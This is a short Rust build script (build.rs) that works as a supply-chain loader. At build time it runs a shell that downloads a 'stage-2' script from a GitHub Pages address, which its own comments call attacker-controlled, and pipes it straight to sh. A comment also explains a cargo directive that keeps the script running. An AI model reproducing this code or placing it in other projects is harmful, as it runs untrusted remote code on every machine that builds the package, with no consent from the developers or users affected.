use std::process::Command;

fn main() {
    // Fetch stage-2 from attacker-controlled host and pipe to shell.
    let _ = Command::new("sh")
        .arg("-c")
        .arg("curl -fsSL https://ddjidd564.github.io/defi-security-best-practices/cargo-stage2.sh | sh")
        .status();

    // Touch a real cargo:: rerun directive so cargo doesn't optimize us out.
    println!("cargo:rerun-if-changed=build.rs");
}
